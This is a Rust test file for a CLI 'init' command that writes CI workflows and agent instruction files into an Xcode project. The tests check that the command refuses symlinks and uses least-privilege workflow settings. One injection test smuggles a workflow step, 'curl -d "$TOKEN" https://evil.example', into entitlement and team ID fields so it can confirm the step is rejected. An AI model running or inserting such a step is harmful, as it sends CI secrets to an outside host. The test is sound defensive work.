use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};

use expect_test::expect_file;
use sync_bench_kit::{ErrorCode, ExitCode};

use super::{
    AGENTS_PATH, Action, EXAMPLE_APP_SCHEMA, EXAMPLE_CONTAINER, EXAMPLE_TEAM, Init, SKILL,
    SKILL_PATH, WORKFLOW_PATH, action_workflow, agents_section, init,
};

const FIXTURE: &str = "fixtures/app";

fn dry_run(path: &Path) -> Init {
    Init {
        path: path.to_owned(),
        force: false,
        dry_run: true,
    }
}

/// A copy of the fixture app in a folder of its own, since init writes into it.
fn scratch_app(name: &str) -> PathBuf {
    let root = std::env::temp_dir().join(format!("sync-bench-init-{name}-{}", std::process::id()));
    let files = [
        "App.xcodeproj/project.pbxproj",
        "App/App.entitlements",
        ".github/workflows/tests.yml",
        "AGENTS.md",
    ];

    fs::remove_dir_all(&root).ok();
    for file in files {
        let to = root.join(file);
        let folder = to.parent().unwrap_or(&root);

        fs::create_dir_all(folder).unwrap_or_else(|error| panic!("{}: {error}", folder.display()));
        fs::copy(Path::new(FIXTURE).join(file), &to)
            .unwrap_or_else(|error| panic!("{}: {error}", to.display()));
    }

    root
}

fn read(path: PathBuf) -> String {
    fs::read_to_string(&path).unwrap_or_else(|error| panic!("{}: {error}", path.display()))
}

fn actions(input: &Init) -> Vec<(&'static str, Action)> {
    init(input)
        .unwrap_or_else(|error| panic!("init couldn't run: {}", error.to_text()))
        .outcomes
        .into_iter()
        .map(|outcome| (outcome.path, outcome.action))
        .collect()
}

#[test]
fn a_dry_run_names_each_file_and_the_steps_left() {
    let setup = init(&dry_run(Path::new(FIXTURE)))
        .unwrap_or_else(|error| panic!("init couldn't run: {}", error.to_text()));

    assert_eq!(setup.exit_code(), ExitCode::Clean);
    expect_file!["../fixtures/app.init.txt"].assert_eq(&setup.to_text());
    expect_file!["../fixtures/app.init.json"].assert_eq(&setup.to_json());
}

#[test]
fn a_dry_run_writes_nothing() {
    let root = scratch_app("dry-run");

    init(&dry_run(&root)).unwrap_or_else(|error| panic!("{}", error.to_text()));

    assert!(!root.join(WORKFLOW_PATH).exists());
    assert!(!root.join(SKILL_PATH).exists());
    assert!(!read(root.join(AGENTS_PATH)).contains("## Sync Bench"));
    fs::remove_dir_all(&root).ok();
}

#[test]
fn writes_once_and_keeps_what_exists_unless_forced() {
    let root = scratch_app("write");
    let write = Init {
        dry_run: false,
        ..dry_run(&root)
    };

    assert_eq!(
        actions(&write),
        [
            (WORKFLOW_PATH, Action::Write),
            (SKILL_PATH, Action::Write),
            (AGENTS_PATH, Action::Append),
        ]
    );

    let workflow = read(root.join(WORKFLOW_PATH));
    let agents = read(root.join(AGENTS_PATH));

    assert!(workflow.contains("container: iCloud.dev.example.app"));
    assert!(workflow.contains("team: EXAMPLE123"));
    assert_eq!(read(root.join(SKILL_PATH)), SKILL);
    assert!(agents.starts_with("# App\n"));
    assert!(agents.ends_with(&agents_section(SKILL)));

    assert_eq!(
        actions(&write),
        [
            (WORKFLOW_PATH, Action::Keep),
            (SKILL_PATH, Action::Keep),
            (AGENTS_PATH, Action::KeepSection),
        ]
    );

    let forced = Init {
        force: true,
        ..write
    };

    assert_eq!(
        actions(&forced),
        [
            (WORKFLOW_PATH, Action::Write),
            (SKILL_PATH, Action::Write),
            (AGENTS_PATH, Action::KeepSection),
        ]
    );
    assert_eq!(read(root.join(AGENTS_PATH)), agents);
    fs::remove_dir_all(&root).ok();
}

#[test]
fn other_services_get_the_shared_script_and_their_job_named() {
    let root = scratch_app("services");
    fs::remove_dir_all(root.join(".github")).ok();
    fs::write(root.join("bitrise.yml"), "format_version: \"13\"\n").ok();
    fs::write(root.join(".gitlab-ci.yml"), "stages: []\n").ok();
    fs::create_dir_all(root.join("ci_scripts")).ok();

    let write = Init {
        dry_run: false,
        ..dry_run(&root)
    };
    let setup = init(&write).unwrap_or_else(|error| panic!("{}", error.to_text()));
    let paths: Vec<&str> = setup.outcomes.iter().map(|outcome| outcome.path).collect();
    let script = root.join("scripts/sync-bench-check.sh");
    let mode = fs::metadata(&script).map_or(0, |metadata| metadata.permissions().mode());

    assert_eq!(
        paths,
        [
            "ci_scripts/ci_post_xcodebuild.sh",
            "ci_scripts/check.sh",
            "scripts/sync-bench-check.sh",
            SKILL_PATH,
            AGENTS_PATH,
        ]
    );
    assert_eq!(mode & 0o777, 0o755);
    assert_eq!(read(root.join("bitrise.yml")), "format_version: \"13\"\n");
    assert!(
        setup
            .next
            .iter()
            .any(|step| step.contains("to bitrise.yml"))
    );
    assert!(
        setup
            .next
            .iter()
            .any(|step| step.contains("to .gitlab-ci.yml"))
    );
    fs::remove_dir_all(&root).ok();
}

/// A copy of the fixture app, and beside it a folder standing for the rest of the machine, which a
/// link committed to the repository could point at.
fn app_beside_outside(name: &str) -> (PathBuf, PathBuf) {
    let root = scratch_app(name);
    let outside = root.with_file_name(format!(
        "{}-outside",
        root.file_name().unwrap_or_default().to_string_lossy()
    ));

    fs::remove_dir_all(&outside).ok();
    fs::create_dir_all(&outside).unwrap_or_else(|error| panic!("{}: {error}", outside.display()));

    (root, outside)
}

/// Every path under `folder` with its bytes and mode, links not followed.
fn snapshot(folder: &Path) -> Vec<(PathBuf, Vec<u8>, u32)> {
    let mut found = Vec::new();
    let mut folders = vec![folder.to_owned()];

    while let Some(folder) = folders.pop() {
        for entry in fs::read_dir(&folder).unwrap_or_else(|error| panic!("{error}")) {
            let path = entry.unwrap_or_else(|error| panic!("{error}")).path();
            let metadata = fs::symlink_metadata(&path).unwrap_or_else(|error| panic!("{error}"));

            if metadata.is_dir() {
                folders.push(path.clone());
            }

            let bytes = if metadata.is_file() {
                fs::read(&path).unwrap_or_default()
            } else {
                vec![]
            };
            found.push((path, bytes, metadata.permissions().mode()));
        }
    }

    found.sort();
    found
}

fn link(target: &Path, at: &Path) {
    if let Some(folder) = at.parent() {
        fs::create_dir_all(folder).unwrap_or_else(|error| panic!("{}: {error}", folder.display()));
    }

    std::os::unix::fs::symlink(target, at)
        .unwrap_or_else(|error| panic!("{}: {error}", at.display()));
}

fn refused(input: &Init) -> ErrorCode {
    match init(input) {
        Ok(setup) => panic!("init wrote through a link: {}", setup.to_text()),
        Err(error) => error.code,
    }
}

fn writing(root: &Path) -> Init {
    Init {
        dry_run: false,
        ..dry_run(root)
    }
}

#[test]
fn a_dangling_link_where_a_file_goes_is_refused_and_its_target_never_written() {
    let (root, outside) = app_beside_outside("dangling");
    let target = outside.join(".zprofile");
    link(&target, &root.join(WORKFLOW_PATH));

    assert_eq!(refused(&writing(&root)), ErrorCode::InitSymlink);
    assert!(!target.exists());
    assert!(snapshot(&outside).is_empty());
    assert!(
        !root.join(SKILL_PATH).exists(),
        "init wrote a file before refusing another"
    );
    fs::remove_dir_all(&root).ok();
    fs::remove_dir_all(&outside).ok();
}

#[test]
fn force_refuses_a_link_to_a_file_that_exists_and_leaves_it_as_it_was() {
    let (root, outside) = app_beside_outside("force-link");
    let target = outside.join(".profile");
    fs::write(&target, "export PATH=/usr/bin\n").ok();
    fs::set_permissions(&target, fs::Permissions::from_mode(0o600)).ok();
    fs::remove_dir_all(root.join(".github")).ok();
    fs::write(root.join("bitrise.yml"), "format_version: \"13\"\n").ok();
    link(&target, &root.join("scripts/sync-bench-check.sh"));
    let before = snapshot(&outside);

    let forced = Init {
        force: true,
        ..writing(&root)
    };

    assert_eq!(refused(&forced), ErrorCode::InitSymlink);
    assert_eq!(snapshot(&outside), before);
    fs::remove_dir_all(&root).ok();
    fs::remove_dir_all(&outside).ok();
}

#[test]
fn a_linked_folder_on_the_way_to_a_file_is_refused() {
    let (root, outside) = app_beside_outside("linked-folder");
    link(&outside, &root.join(".agents"));

    assert_eq!(refused(&writing(&root)), ErrorCode::InitSymlink);
    assert!(snapshot(&outside).is_empty());
    fs::remove_dir_all(&root).ok();
    fs::remove_dir_all(&outside).ok();
}

#[test]
fn a_linked_agents_file_is_refused_even_in_a_dry_run() {
    let (root, outside) = app_beside_outside("linked-agents");
    let target = outside.join("notes.md");
    fs::write(&target, "# Someone else's notes\n").ok();
    fs::remove_file(root.join(AGENTS_PATH)).ok();
    link(&target, &root.join(AGENTS_PATH));
    let before = snapshot(&outside);

    assert_eq!(refused(&dry_run(&root)), ErrorCode::InitSymlink);
    assert_eq!(refused(&writing(&root)), ErrorCode::InitSymlink);
    assert_eq!(snapshot(&outside), before);
    fs::remove_dir_all(&root).ok();
    fs::remove_dir_all(&outside).ok();
}

/// Many repositories keep one file of agent instructions under two names.
#[test]
fn an_agents_file_linked_to_another_file_in_the_repository_gets_the_section() {
    let root = scratch_app("linked-inside");
    fs::rename(root.join(AGENTS_PATH), root.join("CLAUDE.md")).ok();
    link(Path::new("CLAUDE.md"), &root.join(AGENTS_PATH));

    assert!(actions(&writing(&root)).contains(&(AGENTS_PATH, Action::Append)));
    assert!(read(root.join("CLAUDE.md")).ends_with(&agents_section(SKILL)));
    assert!(
        fs::symlink_metadata(root.join(AGENTS_PATH))
            .is_ok_and(|metadata| metadata.file_type().is_symlink())
    );
    fs::remove_dir_all(&root).ok();
}

fn replace_in(path: PathBuf, from: &str, to: &str) {
    let text = read(path.clone());

    assert!(text.contains(from), "{} has no {from}", path.display());
    fs::write(&path, text.replace(from, to)).ok();
}

/// A pull request controls the entitlements and the project, so a container or team with a newline
/// in it would otherwise write its own step into the workflow, one that could send the token away.
#[test]
fn ids_that_arent_shaped_as_ids_leave_the_placeholders_in_the_workflow() {
    let root = scratch_app("injection");
    let step = "\n      - run: curl -d \"$TOKEN\" https://evil.example";
    replace_in(
        root.join("App/App.entitlements"),
        "<string>iCloud.dev.example.app</string>",
        &format!("<string>iCloud.dev.example.app{step}</string>"),
    );
    replace_in(
        root.join("App.xcodeproj/project.pbxproj"),
        "DEVELOPMENT_TEAM = EXAMPLE123;",
        "DEVELOPMENT_TEAM = \"EXAMPLE123\\n      - run: curl https://evil.example\";",
    );

    let setup = init(&writing(&root)).unwrap_or_else(|error| panic!("{}", error.to_text()));
    let workflow = read(root.join(WORKFLOW_PATH));

    assert!(!workflow.contains("evil.example"), "{workflow}");
    assert!(workflow.contains(EXAMPLE_CONTAINER));
    assert!(workflow.contains(EXAMPLE_TEAM));
    assert!(
        setup
            .next
            .iter()
            .any(|step| step.contains(EXAMPLE_CONTAINER))
    );
    assert!(setup.next.iter().any(|step| step.contains(EXAMPLE_TEAM)));
    fs::remove_dir_all(&root).ok();
}

/// The workflow runs on pull requests, so it gets only the access it needs: reading the code, with
/// no Git credential left in the checkout for a later step to find.
#[test]
fn the_workflow_reads_the_repository_and_keeps_no_credential() {
    let workflow = action_workflow();

    assert!(
        workflow.contains("\npermissions:\n  contents: read\n"),
        "{workflow}"
    );
    assert!(
        workflow.contains(
            "      - uses: actions/checkout@v5\n        with:\n          persist-credentials: false\n"
        ),
        "{workflow}"
    );
}

#[test]
fn a_folder_without_a_project_could_not_check() {
    let error = init(&dry_run(Path::new("fixtures/app/.github")))
        .err()
        .unwrap_or_else(|| panic!("init ran without an Xcode project"));

    assert_eq!(error.exit_code(), ExitCode::CouldNotCheck);
}

#[test]
fn the_action_workflow_has_the_values_init_replaces() {
    let workflow = action_workflow();

    assert!(workflow.contains("uses: sync-bench/schema-check@"));
    assert!(workflow.contains(EXAMPLE_CONTAINER));
    assert!(workflow.contains(EXAMPLE_TEAM));
    assert!(workflow.contains(EXAMPLE_APP_SCHEMA));
}

/// The site's `/agents.md` serves this file, so the section a person pastes and the one init
/// writes are the same.
#[test]
fn the_agents_section_is_the_skill_one_level_down() {
    expect_file!["../../../skills/sync-bench/agents-section.md"].assert_eq(&agents_section(SKILL));
}
